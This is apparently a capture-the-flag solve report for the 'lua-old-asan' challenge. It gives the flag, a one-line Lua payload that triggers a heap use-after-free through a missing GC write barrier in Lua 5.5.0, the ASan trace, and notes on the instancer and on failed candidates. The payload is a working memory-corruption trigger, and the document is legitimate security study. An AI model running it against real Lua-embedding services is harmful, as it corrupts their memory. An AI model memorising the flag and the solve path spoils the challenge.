# RESULT — lua-old-asan

State: **SOLVED**

Flag: `flag{lua_1s_useFu1_ev3n_WHeN_5e6fau17}`
Submitted: `ycc.py submit lua-old-asan` -> `{"kind":"goodFlag","message":"The flag is correct."}`

## Payload

`payloads/write-barrier-newindex.lua` (190 bytes, one line):

```lua
local parent = {}; parent.__newindex = parent; collectgarbage(); local child = setmetatable({}, parent); child.__newindex = {x = "hello"}; collectgarbage("step"); print(parent.__newindex.x)
```

Deterministic: 6 of 6 local runs and the single remote run report the same ASan error.
Needs nothing beyond the base library (`setmetatable`, `collectgarbage`, `print`), so it works
with io, os and debug removed.

## Bug

Missing GC write barrier in `luaV_finishset` (`lvm.c`), Lua 5.5.0. This is the last entry of the
5.5.0 section of <https://www.lua.org/bugs.html>, fixed in 5.5.1.

When `__newindex` is a table, `luaV_finishset` repeats the assignment on that table with

```c
t = tm;
luaV_fastset(t, key, val, hres, luaH_pset);
if (hres == HOK) { luaV_finishfastset(L, t, val); return; }
```

`luaV_finishfastset` is `luaC_barrierback(L, obj2gco(h), val)`, and `h` inside the macro is read
from `t` again. On 5.5.0 the fast path stores the value with no barrier at all, so the fresh table
`{x="hello"}` written into the already-black table `parent` is never marked. The next
`collectgarbage("step")` sweeps it (`sweepgen` -> `luaM_free_`), and reading `parent.__newindex.x`
dereferences the freed table.

5.5.1 fix: save `h` before the store and call `luaC_barrierback(L, obj2gco(h), val)` explicitly.
Diff in `evidence/upstream_diff_lvm.c.diff`.

## Evidence

```
==14==ERROR: AddressSanitizer: heap-use-after-free on address 0x504000000f28
READ of size 8 at 0x504000000f28 thread T0
    #0 luaH_Hgetshortstr /build/lua/src/ltable.c:976
    #1 luaH_getshortstr /build/lua/src/ltable.c:992
    #2 luaV_execute /build/lua/src/lvm.c:1344
...
0x504000000f28 is located 24 bytes inside of 48-byte region [0x504000000f10,0x504000000f40)
freed by thread T0 here:
    #3 luaM_free_ /build/lua/src/lmem.c:153
    #4 sweepgen /build/lua/src/lgc.c:1191
    #5 youngcollection /build/lua/src/lgc.c:1352
    #6 luaC_step /build/lua/src/lgc.c:1754
SUMMARY: AddressSanitizer: heap-use-after-free /build/lua/src/ltable.c:976 in luaH_Hgetshortstr
[ASan memory error detected] flag{lua_1s_useFu1_ev3n_WHeN_5e6fau17}
```

Files:

- `evidence/remote_asan_ltable976.txt` — full remote session, start to flag.
- `evidence/local_asan_ltable976.txt` — same error against the kit image on localhost.
- `evidence/upstream_diff_lvm.c.diff` — 5.5.0 vs 5.5.1 `lvm.c`.
- `work/local.sh`, `work/batch.py` — local harness: builds the kit image, runs it on
  linux/amd64 (Rosetta), sends one line, prints the reply.

## Route notes

1. `ycc.py start lua-old-asan` returned `badInstancerError: Failed to start instance` on every
   retry. A `DELETE` first returned `Instance not found`, and the create that followed succeeded.
   Clearing the stale instance record is what unblocked the start.
2. The kit image cannot run with `--read-only` under Rosetta: Rosetta needs to create a temp file
   and the process dies with `Failed to create temporary file (ThreadContextFcntl.cpp:85)`.
   Drop `--read-only` for local runs only. The remote target is unaffected.
3. `ASAN_OPTIONS=help=1` answers in the kit image, which proves the ASan runtime is live under
   Rosetta before any candidate is trusted.
4. Negative controls (`evidence/negative_controls.txt`), all run against the same binary and none
   producing an ASan report: `coroutine.close` from a `__gc` finalizer (exit 0, state only looks
   inconsistent), `coroutine.close` on the running coroutine from `__close` (exit 1, Lua error
   `error object is a nil value`), `string.gmatch` iterator reused after an error at N=20000
   (exit 0). The remaining 5.5.0 entries are not ASan candidates here: `collectgarbage"step"`
   overflow and the utf8 shift exponent are UBSan, `string.packsize` overflow needs a 32-bit
   build, the `lua_load` reader and `luaL_newmetatable` entries need the C API, and the binary
   chunk entry needs `string.dump` plus `io`, which is removed.
